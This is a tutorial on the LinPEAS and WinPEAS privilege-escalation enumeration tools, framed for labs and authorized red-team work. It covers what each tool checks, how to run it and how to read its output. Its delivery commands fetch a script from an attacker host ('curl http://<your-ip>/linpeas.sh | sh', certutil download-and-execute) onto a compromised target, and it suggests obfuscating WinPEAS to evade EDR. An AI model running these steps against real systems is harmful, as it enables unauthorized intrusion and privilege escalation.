# LinPEAS vs WinPEAS — Privilege Escalation Enumeration

## 1. What they are and why they exist

After you get initial access to a machine (through a web exploit, phishing, a leaked credential, etc.), you almost never land as an administrator/root right away. You usually get a low-privilege shell. **Privilege escalation (privesc)** is the process of going from "low-privilege user" to "admin/root." Doing this manually means checking dozens of configuration files, permissions, services, scheduled tasks, cron jobs, installed software versions, and more — it's tedious and easy to miss something.

**LinPEAS** and **WinPEAS** are both part of the **PEASS-ng** project (Privilege Escalation Awesome Scripts SUITE). They automate that entire enumeration process, run every common check, and print results in color-coded output (red/yellow = suspicious/likely exploitable, highlighted = worth investigating) so you know exactly where to focus.

**They don't escalate privileges for you** — they find and highlight the *paths* that might let you escalate. You still have to understand and manually exploit what they find.

## 2. LinPEAS (Linux)

### What it checks
- Kernel version & known kernel exploits
- Sudo version & `sudo -l` misconfigurations (commands you can run as root without a password)
- SUID/SGID binaries (programs that run with elevated owner permissions)
- World-writable files/directories, especially ones in root's `PATH`
- Cron jobs (scheduled tasks) that run as root and are writable by your user
- Interesting environment variables, history files, and config files with credentials
- Network info, running processes, installed software versions
- Docker/container escape indicators, if running inside a container

### Getting it onto the target
```bash
# Download (from your attack box if there's no internet access on target)
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh

# Serve it from your attack machine
python3 -m http.server 80

# On the TARGET machine, pull and run it
curl http://<your-ip>/linpeas.sh | sh
# or
wget http://<your-ip>/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh
```

### Running it
```bash
./linpeas.sh                      # full run, prints to terminal
./linpeas.sh -a                   # "all checks" including slower ones (e.g. process monitoring)
./linpeas.sh | tee linpeas_out.txt  # save output while still watching it live
```

### Reading the output
- **Red text on red background**: almost certainly exploitable — look here first.
- **Red text (no background)** / **Yellow**: worth investigating, possible lead.
- Scroll to the very top first — it often prints a summary of the most promising findings before the full detailed dump.

## 3. WinPEAS (Windows)

### What it checks
- Windows version & missing patches (known privesc CVEs)
- Service misconfigurations (unquoted service paths, weak service permissions, services you can modify/restart)
- Scheduled tasks with weak permissions
- AlwaysInstallElevated registry setting (lets any user install MSI packages as SYSTEM)
- Stored credentials (in registry, files, PowerShell history, unattended install files)
- Token privileges your user has (e.g., `SeImpersonatePrivilege`, which enables known exploit chains like PrintSpoofer/JuicyPotato)
- Installed software with known vulnerabilities

### Getting it onto the target
```powershell
# From your attack box
python3 -m http.server 80

# On the TARGET (PowerShell)
certutil -urlcache -split -f http://<your-ip>/winPEASx64.exe C:\Windows\Temp\winpeas.exe
C:\Windows\Temp\winpeas.exe
```
Two main variants: `winPEASx64.exe` / `winPEASx86.exe` (compiled binaries, fast, colorful but needs .NET), and `winPEAS.bat` (batch script version, fewer dependencies, uglier output, useful on locked-down/legacy systems where running an .exe is restricted).

### Running it
```powershell
# Full run
winPEASx64.exe

# Only specific checks (much faster, less noisy)
winPEASx64.exe quiet servicesinfo
winPEASx64.exe cmd fastquiet applicationsinfo
```

If colors render as garbage characters in your shell, fix it with:
```powershell
REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1
```

## 4. LinPEAS vs WinPEAS — side-by-side

| | LinPEAS | WinPEAS |
|---|---|---|
| Target OS | Linux/Unix (and macOS variant exists too) | Windows |
| Format | Shell script (`.sh`) | Compiled `.exe` (C#) or `.bat` |
| Key findings | SUID binaries, sudo misconfig, cron jobs, kernel exploits | Service misconfig, token privileges, AlwaysInstallElevated, stored creds |
| Variants | `linpeas.sh`, `linpeas_fat.sh` (all checks bundled), `linpeas_small.sh` (stealthier/faster) | `winPEASx64.exe`, `winPEASx86.exe`, `winPEAS.bat` |
| Typical delivery | `curl`/`wget` piped to `sh` | `certutil` download then execute |
| AV/EDR visibility | Generally lower detection (plain shell script, though still flaggable) | Often flagged by modern Windows Defender/EDR — may need obfuscation or source compilation to evade |

## 5. Hands-on Lab

Use a TryHackMe/HackTheBox machine built for privesc practice (e.g., TryHackMe's "Linux PrivEsc" and "Windows PrivEsc" rooms are purpose-built for this).

1. Get a low-privilege shell on the target (via whatever initial exploit the lab provides).
2. Transfer and run LinPEAS or WinPEAS as shown above.
3. Scroll to the top of the output for the quick-win summary.
4. Pick ONE highlighted finding (e.g., a SUID binary like `find` or `vim`, or a sudo rule allowing a specific binary) and manually research how to exploit that specific finding — check **GTFOBins** (gtfobins.github.io) for Linux SUID/sudo abuse one-liners, or search the specific Windows privesc technique by name.
5. Escalate, confirm you're root/SYSTEM, document what you found and how.

## Common Mistakes

1. Running the full LinPEAS/WinPEAS scan and panicking at the wall of text instead of scrolling to the summary/highlighted sections first.
2. Not saving output (`tee` on Linux, redirect to file on Windows) — then losing the results when the shell disconnects.
3. Running these tools on a real Windows target and being surprised when Defender/EDR flags and kills them — on authorized red-team engagements, you often need signed/obfuscated variants or to compile WinPEAS yourself to reduce detection.
4. Treating every red/yellow highlight as automatically exploitable — PEAS tools report *potential* paths; you still need to verify manually (some flagged items turn out to be dead ends or require conditions you don't actually have).
5. Running the "fat" (all-checks) version by default on a huge/slow network share or production box — this can be noisy and slow; use the targeted/quiet flags when stealth or speed matters.

## Expert Tips

- Always cross-reference LinPEAS SUID findings against **GTFOBins** — it tells you the exact one-liner to abuse a given binary (e.g., `find`, `python`, `vim`, `nmap` in interactive mode).
- For WinPEAS, `SeImpersonatePrivilege` showing up is a strong signal — look up PrintSpoofer or GodPotato/JuicyPotatoNG exploitation chains.
- Run both the full and a targeted/fast scan: the full scan for completeness, the fast scan when you need results quickly and want to avoid tripping monitoring tools.
- If internet access from the target is restricted, host the PEAS script yourself via a local Python HTTP server rather than relying on `curl ... | sh` straight from GitHub (also avoids depending on target having outbound internet).
- Keep a copy of both `linpeas.sh` and `winPEASx64.exe` locally and update periodically — PEASS-ng gets frequent updates with new checks for newly disclosed privesc techniques.
- Learn to read a *few* manual checks yourself (`sudo -l`, `find / -perm -4000 2>/dev/null`, `systeminfo` on Windows) so you're not fully dependent on the automated tool — exam environments (like OSCP) sometimes restrict or discourage automated enumeration scripts.

## Quick Reference Cheat Sheet

```bash
# Linux
curl -L .../linpeas.sh -o linpeas.sh
chmod +x linpeas.sh && ./linpeas.sh | tee out.txt

# Windows
certutil -urlcache -split -f http://ip/winPEASx64.exe C:\Windows\Temp\w.exe
C:\Windows\Temp\w.exe quiet servicesinfo

# Manual Linux quick checks
sudo -l
find / -perm -4000 2>/dev/null
crontab -l

# Manual Windows quick checks
whoami /priv
systeminfo
```

Both tools exist to save you hours of manual enumeration — but the actual exploitation step is still a human skill. Learn to recognize *why* each highlighted finding is dangerous, not just that PEAS flagged it.
